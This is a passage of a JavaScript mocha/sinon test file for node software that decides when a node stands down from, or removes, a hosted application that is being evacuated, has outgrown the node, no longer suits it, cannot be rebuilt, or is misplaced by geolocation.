      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnceWithExactly(stopStub, 'server_appone', 'stopped', 'standing down to hand the app back');
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    // appReconciler takes a g: component's desired state from controllerDesired: a
    // container stopped while that still reads 'running' is started again on the
    // next pass, and the node, excluded from the election, never leaves.
    it('stops it through the reconciler, never by stopping the container itself', async () => {
      const directStop = sinon.stub(dockerService, 'appDockerStop').resolves();

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnce(stopStub);
      sinon.assert.notCalled(directStop);
      sinon.assert.callOrder(stopStub, actualStub);
    });

    it('does not count as a departure, so the pacing interval is not spent', async () => {
      // noteEvacuated starts the 6h gap before the next app may go. Spending it
      // on a pass that removed nothing would leave the node stood down and then
      // idle for hours before it could finish leaving.
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(residentialNodeDosService.noteEvacuated);
    });

    it('is one action per pass, like a removal', async () => {
      dbHelper.findInDatabase.resolves(installed('appone', 'apptwo', 'appthree'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnce(stopStub);
    });

    it('never stands down for SURPLUS, only for EVACUATION', async () => {
      // SURPLUS picks the JUNIOR instance and the primary is the senior one, so
      // a surplus giver-up is never the primary. Acting on the code here would
      // stop a container for a case that cannot arise.
      residentialNodeDosService.isEvacuating.returns(false);
      registryManager.appLocation.resolves(
        locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL),
      );

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(stopStub);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    // A pass at block time `ms`, on a multiple of its period, the pass before it one turn-hour earlier.
    const passAtMs = (ms) => ({
      ...GIVE_UP_PASS, time: Math.floor(ms / 1000), previousTime: Math.floor(ms / 1000) - 1320,
    });
    const stoodDownTurn = () => residentialNodeDosService.turnOf(GIVE_UP_PASS.time * 1000);
    const nextOwnedTurn = () => {
      let turn = stoodDownTurn() + 1;
      while (!residentialNodeDosService.ownsTurn(HOLDERS, OWN, turn)) turn += 1;
      return turn;
    };
    const releases = (logWarn) => logWarn.getCalls()
      .map((c) => String(c.args[0]))
      .filter((line) => line.includes('standing for election again'));

    it('stands for election again once it has owned a whole turn since, rather than holding a stopped app forever', async () => {
      // The state this guards against: stood down, and then unable to leave
      // anyway because the peer that held the folder went away. A component
      // stopped HERE and running NOWHERE is worse than the stuck-but-serving
      // state the stand-down exists to fix, so the node stops trying to leave
      // and stands for election again.
      const logWarn = sinon.stub(log, 'warn');
      evacuationSafety.canSafelyRemoveApp.onFirstCall().resolves({
        safe: false, code: 'STAND_DOWN_REQUIRED', reason: 'stop first', standDown: ['server_appone'],
      });
      evacuationSafety.canSafelyRemoveApp.resolves({
        safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it',
      });
      const { TURN_MS } = residentialNodeDosService;

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      await advancedWorkflows.checkAndRemoveApplicationInstance(passAtMs((nextOwnedTurn() + 1) * TURN_MS));

      expect(releases(logWarn)).to.have.lengthOf(1);
      expect(releases(logWarn)[0]).to.include('server_appone');
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('holds the stand-down through the next turn it owns', async () => {
      // Also the mutation guard for the test above: a release that fired before
      // the owned turn had ended would still pass that test and not this one.
      const logWarn = sinon.stub(log, 'warn');
      evacuationSafety.canSafelyRemoveApp.onFirstCall().resolves({
        safe: false, code: 'STAND_DOWN_REQUIRED', reason: 'stop first', standDown: ['server_appone'],
      });
      evacuationSafety.canSafelyRemoveApp.resolves({
        safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it',
      });
      const { TURN_MS } = residentialNodeDosService;
      const owned = nextOwnedTurn();

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      for (let turn = stoodDownTurn() + 1; turn <= owned; turn += 1) {
        // eslint-disable-next-line no-await-in-loop
        await advancedWorkflows.checkAndRemoveApplicationInstance(passAtMs((turn * TURN_MS) + (TURN_MS - 1000)));
      }

      expect(releases(logWarn)).to.have.lengthOf(0);
    });

    it('stands for election again once the node stops evacuating', async () => {
      const logWarn = sinon.stub(log, 'warn');
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      residentialNodeDosService.isEvacuating.returns(false);
      evacuationSafety.canSafelyRemoveApp.resolves({ safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      expect(releases(logWarn)).to.have.lengthOf(1);
      expect(releases(logWarn)[0]).to.include('no longer leaving the app');
    });

    it('leaves a component it could not stop unmarked, so the next pass retries', async () => {
      // Marking a component this node is still writing to would make it
      // unelectable for something it is running - the worst of both states.
      stopStub.rejects(new Error('lock store unreadable'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledTwice(stopStub);
    });

    it('does not mark a component whose stop was refused rather than thrown', async () => {
      // THE SHAPE A LIVE NODE SEES. appDockerStop REPORTS a refusal instead of
      // throwing one - it catches internally and answers { stopped, running,
      // unavailable, errors } - so the catch beside it fires only on an
      // unexpected throw. The test above passes because dockerActual throws in
      // this environment; on a node docker answers cleanly and simply says the
      // container is still up, no throw happens, and the component was marked on
      // the strength of the stop having been CALLED.
      //
      // Marking it there excludes this node from the election for a component it
      // is still running - precisely the state the guard's own comment says it
      // exists to avoid - until it has owned a whole turn since.
      actualStub.resolves({ reachable: true, indeterminate: false, running: true });
      const logWarn = sinon.stub(log, 'warn');

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      // Unmarked, so the next pass tries the stop again.
      sinon.assert.calledTwice(stopStub);
      const stoodDown = logWarn.getCalls()
        .map((c) => String(c.args[0]))
        .filter((line) => line.includes('standing down as'));
      expect(stoodDown, 'reported a stand-down for a component still running').to.have.lengthOf(0);
    });
  });

  // An update this node cannot hold leaves the way a misplaced app does: in
  // turn, one holder per refill, and until then it runs here as it is.
  // A primary of a g: app this node hands back stops its component first, and
  // stays stopped while the node is still leaving the app for that reason.
  // `ownTurn` is a pass in a turn this node owns; `reasonGone` makes the reason
  // no longer hold.
  function standsDownWhileLeaving(ownTurn, reasonGone) {
    describe('as the primary of a g: app', () => {
      const STOPPED = { reachable: true, indeterminate: false, running: false };
      let stopStub;
      const releases = (logWarn) => logWarn.getCalls()
        .map((c) => String(c.args[0]))
        .filter((line) => line.includes('no longer leaving the app'));

      beforeEach(() => {
        stopStub = sinon.stub(appReconciler, 'setControllerDesiredAndWait').resolves(true);
        sinon.stub(appReconciler, 'dockerActual').resolves(STOPPED);
        evacuationSafety.canSafelyRemoveApp.resolves({
          safe: false, code: 'STAND_DOWN_REQUIRED', reason: 'stop the component first', standDown: ['server_appone'],
        });
      });

      it('stops its component instead of removing the app', async () => {
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.calledOnceWithExactly(stopStub, 'server_appone', 'stopped', 'standing down to hand the app back');
        sinon.assert.notCalled(appUninstaller.removeAppLocally);
      });

      it('holds the stand-down while it is still leaving, and releases it once it is not', async () => {
        const logWarn = sinon.stub(log, 'warn');
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
        evacuationSafety.canSafelyRemoveApp.resolves({ safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it' });

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
        expect(releases(logWarn), 'released while still leaving').to.have.lengthOf(0);

        reasonGone();
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
        expect(releases(logWarn), 'released once no longer leaving').to.have.lengthOf(1);
      });
    });
  }

  describe('leaving an app whose registered specification no longer fits this node', () => {
    const PASS_S = 1320;
    const SHORTFALL = 'Insufficient RAM on Flux Node to spawn an application';
    let shortfall;

    const turnOwnedBy = (key) => {
      let turn = residentialNodeDosService.turnOf(GIVE_UP_PASS.time * 1000);
      while (!handbackTurns.ownsTurn(HOLDERS, holderOf(key), turn)) turn += 1;
      return turn;
    };
    const passInto = (turn, offsetS) => {
      const time = ((turn * residentialNodeDosService.TURN_MS) / 1000) + offsetS;
      return { ...GIVE_UP_PASS, time, previousTime: time - PASS_S };
    };
    const ownTurn = () => passInto(turnOwnedBy(OWN_KEY), 2 * PASS_S);

    beforeEach(() => {
      dbHelper.findInDatabase.resolves([{ name: 'appone', instances: 3, hash: 'installedhash' }]);
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL));
      registryManager.getApplicationGlobalSpecifications.resolves({
        name: 'appone', version: 8, instances: 3, hash: 'registeredhash',
      });
      shortfall = sinon.stub(hwRequirements, 'hwShortfall').resolves(SHORTFALL);
    });

    it('removes the app in a turn it owns', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
      expect(appUninstaller.removeAppLocally.firstCall.args[0]).to.equal('appone');
    });

    it('judges the registered specification without the app\'s own share', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledWithMatch(shortfall, { name: 'appone', hash: 'registeredhash' }, { replacing: 'appone' });
    });

    it('waits while another holder owns the turn', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(turnOwnedBy('key-b'), 2 * PASS_S));

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('stays while the gap a departure left is unfilled', async () => {
      registryManager.signedHoldersOf.resolves(HOLDERS.slice(0, 2));
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not move an app the node can hold at its registered specification', async () => {
      shortfall.resolves(null);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not move an app when what the node has or holds cannot be read', async () => {
      shortfall.rejects(new Error('Unable to obtain the storage of this Flux Node from its benchmarks. Aborting.'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not judge an app already at its registered specification', async () => {
      registryManager.getApplicationGlobalSpecifications.resolves({
        name: 'appone', version: 8, instances: 3, hash: 'installedhash',
      });

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(shortfall);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('names OUTGROWN, and leaves a spare copy to the surplus trim', async () => {
      const holders = [...HOLDERS, holding('key-d')];

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'appone', instances: 3 },
        locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127'),
        LOCAL,
        { turn: { ...TURN, holders }, outgrown: SHORTFALL },
      );

      expect(decision).to.include({ giveUp: false, reason: advancedWorkflows.GiveUpReason.OUTGROWN, code: 'ABOVE_INSTANCE_COUNT' });
    });

    standsDownWhileLeaving(() => ownTurn(), () => shortfall.resolves(null));
  });

  // An update asking for a kind of node this one is not leaves the same way.
  describe('leaving an app whose registered specification asks for another kind of node', () => {
    const PASS_S = 1320;
    const UNSUITED = 'it requires a static IP address and this node is behind NAT';
    let unsuited;

    const turnOwnedBy = (key) => {
      let turn = residentialNodeDosService.turnOf(GIVE_UP_PASS.time * 1000);
      while (!handbackTurns.ownsTurn(HOLDERS, holderOf(key), turn)) turn += 1;
      return turn;
    };
    const passInto = (turn, offsetS) => {
      const time = ((turn * residentialNodeDosService.TURN_MS) / 1000) + offsetS;
      return { ...GIVE_UP_PASS, time, previousTime: time - PASS_S };
    };
    const ownTurn = () => passInto(turnOwnedBy(OWN_KEY), 2 * PASS_S);

    beforeEach(() => {
      dbHelper.findInDatabase.resolves([{ name: 'appone', instances: 3, hash: 'installedhash' }]);
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL));
      registryManager.getApplicationGlobalSpecifications.resolves({
        name: 'appone', version: 8, instances: 3, hash: 'registeredhash', staticip: true,
      });
      sinon.stub(hwRequirements, 'hwShortfall').resolves(null);
      unsuited = sinon.stub(hwRequirements, 'nodeKindShortfall').resolves(UNSUITED);
    });

    it('removes the app in a turn it owns', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
      expect(appUninstaller.removeAppLocally.firstCall.args[0]).to.equal('appone');
    });

    it('judges the registered specification', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledWithMatch(unsuited, { name: 'appone', hash: 'registeredhash' });
    });

    it('waits while another holder owns the turn', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(turnOwnedBy('key-b'), 2 * PASS_S));

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('judges an enterprise specification it cannot decrypt as registered', async () => {
      registryManager.getApplicationGlobalSpecifications.withArgs('appone', { sealedAsRegistered: true }).resolves({
        name: 'appone', version: 8, instances: 3, hash: 'registeredhash', enterprise: 'sealed', compose: [],
      });

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledWithMatch(unsuited, { hash: 'registeredhash', enterprise: 'sealed' });
      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
    });

    it('has the safety gate judge the data this node installed, against the registered instance count', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(evacuationSafety.canSafelyRemoveApp);
      const deps = evacuationSafety.canSafelyRemoveApp.firstCall.args[1];
      expect(await deps.installedSpecification('appone')).to.include({ name: 'appone', hash: 'installedhash' });
      registryManager.getApplicationGlobalSpecifications.resetHistory();
      await deps.getApplicationGlobalSpecifications('appone');
      sinon.assert.calledOnceWithExactly(registryManager.getApplicationGlobalSpecifications, 'appone', { sealedAsRegistered: true });
    });

    it('does not move an app whose registered specification this kind of node runs', async () => {
      unsuited.resolves(null);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    describe('a registered specification this node found it cannot run', () => {
      const REASON = 'Architecture amd64 not supported by org/web:2';
      const FOUND = 'sha256:found';
      const image = (digest = FOUND) => ({ component: 'web', repotag: 'org/web:2', digest });
      let tagNow;

      beforeEach(() => {
        unsuited.resolves(null);
        registryManager.getApplicationGlobalSpecifications.resolves({
          name: 'appone',
          version: 8,
          instances: 3,
          hash: 'registeredhash',
          compose: [
            { name: 'db', repotag: 'org/db:1', repoauth: '' },
            { name: 'web', repotag: 'org/web:2', repoauth: 'webuser:webpass' },
          ],
        });
        tagNow = sinon.stub(imageUpdateService, 'getRemoteManifestDigest').resolves({ error: null, digest: FOUND });
      });
      afterEach(() => unrunnableSpecifications.clear());

      it('removes the app in a turn it owns while the tag names the build it found', async () => {
        unrunnableSpecifications.record('appone', 'registeredhash', REASON, image());

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.calledOnceWithExactly(tagNow, 'org/web:2', 'webuser:webpass', 8, 'appone');
        sinon.assert.calledOnce(appUninstaller.removeAppLocally);
        expect(appUninstaller.removeAppLocally.firstCall.args[0]).to.equal('appone');
      });

      it('keeps the app, and forgets the finding, once the tag names another build', async () => {
        unrunnableSpecifications.record('appone', 'registeredhash', REASON, image());
        tagNow.resolves({ error: null, digest: 'sha256:republished' });

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.notCalled(appUninstaller.removeAppLocally);
        expect(unrunnableSpecifications.reasonFor('appone', 'registeredhash')).to.equal(null);
      });

      it('keeps the app, and the finding, when the registry gives no digest', async () => {
        unrunnableSpecifications.record('appone', 'registeredhash', REASON, image());
        tagNow.resolves({ error: 'rate_limited', digest: null });

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.notCalled(appUninstaller.removeAppLocally);
        expect(unrunnableSpecifications.reasonFor('appone', 'registeredhash')).to.equal(REASON);
      });

      it('keeps the app when no digest was recorded for the build it found, without asking the registry', async () => {
        unrunnableSpecifications.record('appone', 'registeredhash', REASON, image(null));

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.notCalled(tagNow);
        sinon.assert.notCalled(appUninstaller.removeAppLocally);
      });

      it('asks the registry only in a turn it owns', async () => {
        unrunnableSpecifications.record('appone', 'registeredhash', REASON, image());

        await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(turnOwnedBy('key-b'), 2 * PASS_S));

        sinon.assert.notCalled(tagNow);
        sinon.assert.notCalled(appUninstaller.removeAppLocally);
      });

      it('does not ask the registry when the app leaves for another kind of node', async () => {
        unsuited.resolves(UNSUITED);
        unrunnableSpecifications.record('appone', 'registeredhash', REASON, image());

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.notCalled(tagNow);
        sinon.assert.calledOnce(appUninstaller.removeAppLocally);
      });

      it('does not move the app once another specification is the registered one', async () => {
        unrunnableSpecifications.record('appone', 'olderhash', REASON, image());

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.notCalled(appUninstaller.removeAppLocally);
      });
    });

    it('does not move an app when what kind of node this is cannot be read', async () => {
      unsuited.rejects(new Error('table unavailable'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not judge an app already at its registered specification', async () => {
      registryManager.getApplicationGlobalSpecifications.resolves({
        name: 'appone', version: 8, instances: 3, hash: 'installedhash', staticip: true,
      });

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(unsuited);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('names UNSUITED, and leaves a spare copy to the surplus trim', async () => {
      const holders = [...HOLDERS, holding('key-d')];

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'appone', instances: 3 },
        locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127'),
        LOCAL,
        { turn: { ...TURN, holders }, unsuited: UNSUITED },
      );

      expect(decision).to.include({ giveUp: false, reason: advancedWorkflows.GiveUpReason.UNSUITED, code: 'ABOVE_INSTANCE_COUNT' });
    });

    standsDownWhileLeaving(() => ownTurn(), () => unsuited.resolves(null));
  });

  describe('leaving a synced app a container of which this node cannot rebuild', () => {
    const PASS_S = 1320;
    let isUnbuildable;

    const turnOwnedBy = (key) => {
      let turn = residentialNodeDosService.turnOf(GIVE_UP_PASS.time * 1000);
      while (!handbackTurns.ownsTurn(HOLDERS, holderOf(key), turn)) turn += 1;
      return turn;
    };
    const passInto = (turn, offsetS) => {
      const time = ((turn * residentialNodeDosService.TURN_MS) / 1000) + offsetS;
      return { ...GIVE_UP_PASS, time, previousTime: time - PASS_S };
    };
    const ownTurn = () => passInto(turnOwnedBy(OWN_KEY), 2 * PASS_S);
    const installedAs = (compose) => {
      const spec = {
        name: 'appone', version: 8, instances: 3, hash: 'samehash', compose,
      };
      dbHelper.findInDatabase.resolves([spec]);
      registryManager.getApplicationGlobalSpecifications.resolves(spec);
    };

    beforeEach(() => {
      installedAs([{ name: 'www', containerData: '/data' }, { name: 'db', containerData: 'g:/data' }]);
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL));
      isUnbuildable = sinon.stub(appsRuntimeState, 'isUnbuildable').resolves(false);
      isUnbuildable.withArgs('db_appone').resolves(true);
    });

    it('removes the app in a turn it owns', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
      expect(appUninstaller.removeAppLocally.firstCall.args[0]).to.equal('appone');
    });

    it('removes it for a component that does not sync, too', async () => {
      isUnbuildable.withArgs('db_appone').resolves(false);
      isUnbuildable.withArgs('www_appone').resolves(true);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
    });

    it('waits while another holder owns the turn', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(turnOwnedBy('key-b'), 2 * PASS_S));

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('keeps the copy the safety gate refuses to let go', async () => {
      evacuationSafety.canSafelyRemoveApp.resolves({ safe: false, code: 'NO_SYNCED_PEER', reason: 'no peer' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(evacuationSafety.canSafelyRemoveApp);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('keeps an app that syncs nothing', async () => {
      installedAs([{ name: 'db', containerData: '/data' }]);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('keeps an app whose containers this node can rebuild', async () => {
      isUnbuildable.withArgs('db_appone').resolves(false);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('keeps an app whose container was rebuilt after the pass read its record', async () => {
      isUnbuildable.withArgs('db_appone').onSecondCall().resolves(false);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledTwice(isUnbuildable.withArgs('db_appone'));
      sinon.assert.notCalled(evacuationSafety.canSafelyRemoveApp);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('keeps an app whose record cannot be read', async () => {
      isUnbuildable.withArgs('db_appone').rejects(new Error('database unavailable'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('names UNBUILDABLE, and holds while the app is short of its count', async () => {
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'appone', instances: 3 },
        locations(LOCAL, '5.6.7.8:16127'),
        LOCAL,
        { turn: { ...TURN, holders: HOLDERS.slice(0, 2) }, unbuildable: 'db_appone' },
      );

      expect(decision).to.include({ giveUp: false, reason: advancedWorkflows.GiveUpReason.UNBUILDABLE, code: 'BELOW_INSTANCE_COUNT' });
    });

    standsDownWhileLeaving(() => ownTurn(), () => isUnbuildable.withArgs('db_appone').resolves(false));
  });

  describe('leaving an app whose geolocation no longer admits this node', () => {
    const TABLE_FAIL = {
      verdict: hwRequirements.GeoVerdict.FAIL, source: hwRequirements.GeoSource.TABLE, reason: 'not matching',
    };
    const PASS_S = 1320;
    let geolocationVerdict;

    // The first turn at or after GIVE_UP_PASS's that `key` owns.
    const turnOwnedBy = (key) => {
      let turn = residentialNodeDosService.turnOf(GIVE_UP_PASS.time * 1000);
      while (!handbackTurns.ownsTurn(HOLDERS, holderOf(key), turn)) turn += 1;
      return turn;
    };
    // A pass due `offsetS` into a turn, the pass before it one pass earlier.
    const passInto = (turn, offsetS) => {
      const time = ((turn * residentialNodeDosService.TURN_MS) / 1000) + offsetS;
      return { ...GIVE_UP_PASS, time, previousTime: time - PASS_S };
    };
    // Its pass before falls in the same turn.
    const ownTurn = () => passInto(turnOwnedBy(OWN_KEY), 2 * PASS_S);
    const releases = (published) => published.getCalls()
      .filter((call) => call.args[0] === 'giveUp:standDownReleased')
      .map((call) => call.args[1]);

    beforeEach(() => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL));
      registryManager.getApplicationGlobalSpecifications.resolves({
        name: 'appone', version: 8, instances: 3, geolocation: ['acEU_GB'],
      });
      geolocationVerdict = sinon.stub(hwRequirements, 'appGeolocationVerdict').resolves(TABLE_FAIL);
    });

    it('removes the app in a turn it owns', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
      expect(appUninstaller.removeAppLocally.firstCall.args[0]).to.equal('appone');
    });

    it('waits while another holder owns the turn', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(turnOwnedBy('key-b'), 2 * PASS_S));

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('waits on the first pass of a turn it owns', async () => {
      // The pass before fell in the turn before.
      await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(turnOwnedBy(OWN_KEY), PASS_S / 2));

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('judges the global specification, not the installed record', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(geolocationVerdict);
      expect(geolocationVerdict.firstCall.args[0].geolocation).to.deep.equal(['acEU_GB']);
    });

    it('does not move an app on a FAIL that rests on the node\'s own report', async () => {
      geolocationVerdict.resolves({ ...TABLE_FAIL, source: hwRequirements.GeoSource.SELF });

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not move an app on an UNKNOWN verdict', async () => {
      geolocationVerdict.resolves({ verdict: hwRequirements.GeoVerdict.UNKNOWN, source: null, reason: 'unproven' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not move an app whose global specification cannot be read', async () => {
      registryManager.getApplicationGlobalSpecifications.resolves(null);

      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('stays while the gap a departure left is unfilled, and says so under its own reason', async () => {
      // One holder has left and nothing correctly placed has taken the gap:
      // this one keeps the app, and its data, where it is.
      const logWarn = sinon.stub(log, 'warn');
      registryManager.signedHoldersOf.resolves(HOLDERS.slice(0, 2));
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', LOCAL));

      for (let pass = 0; pass < 12; pass += 1) {
        // eslint-disable-next-line no-await-in-loop
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
      }

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      const escalations = logWarn.getCalls()
        .map((call) => String(call.args[0]))
        .filter((line) => /refused 12 passes running \(MISPLACED, BELOW_INSTANCE_COUNT\)/.test(line));
      expect(escalations).to.have.lengthOf(1);
    });

    it('leaves a spare copy to the surplus trim', async () => {
      const holders = [...HOLDERS, holding('key-d')];

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'appone', instances: 3 },
        locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127'),
        LOCAL,
        { turn: { ...TURN, holders }, misplaced: TABLE_FAIL },
      );

      expect(decision).to.include({ giveUp: false, reason: advancedWorkflows.GiveUpReason.MISPLACED, code: 'ABOVE_INSTANCE_COUNT' });
    });

    it('does not remove once the chain has reached the next pass', async () => {
      const pass = ownTurn();
      daemonServiceUtils.executeCall.withArgs('getBlockCount').resolves({ status: 'success', data: pass.height + pass.period });

      await advancedWorkflows.checkAndRemoveApplicationInstance(pass);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not spend the evacuation interval on a misplaced departure', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
      sinon.assert.notCalled(residentialNodeDosService.noteEvacuated);
    });

    describe('a misplaced primary', () => {
      let stop;

      beforeEach(() => {
        stop = sinon.stub(appReconciler, 'setControllerDesiredAndWait').resolves(true);
        sinon.stub(appReconciler, 'dockerActual').resolves({ reachable: true, indeterminate: false, running: false });
        evacuationSafety.canSafelyRemoveApp.resolves({
          safe: false, code: 'STAND_DOWN_REQUIRED', reason: 'stop first', standDown: ['server_appone'],
        });
      });

      it('stands down instead of removing the app', async () => {
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        sinon.assert.calledOnceWithExactly(stop, 'server_appone', 'stopped', 'standing down to hand the app back');
        sinon.assert.notCalled(appUninstaller.removeAppLocally);
      });

      it('stands for election again once the app is no longer misplaced', async () => {
        const published = sinon.spy(fluxEventBus, 'publish');
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
        geolocationVerdict.resolves({ verdict: hwRequirements.GeoVerdict.PASS, source: null, reason: null });

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        expect(releases(published)).to.deep.equal([{ identifier: 'server_appone', reason: 'NOT_LEAVING' }]);
      });

      [
        ['the read fails', () => geolocationVerdict.rejects(new Error('database busy'))],
        ['the specification cannot be read', () => registryManager.getApplicationGlobalSpecifications.resolves(null)],
        ['the region is unproven', () => geolocationVerdict.resolves({ verdict: hwRequirements.GeoVerdict.UNKNOWN, source: null, reason: 'not set' })],
      ].forEach(([name, arrange]) => {
        it(`stays stood down when ${name}`, async () => {
          const published = sinon.spy(fluxEventBus, 'publish');
          await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
          arrange();

          await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

          expect(releases(published)).to.deep.equal([]);
          sinon.assert.calledOnce(stop);
        });
      });

      it('leaves on the owned turn however long the placement stays unread', async () => {
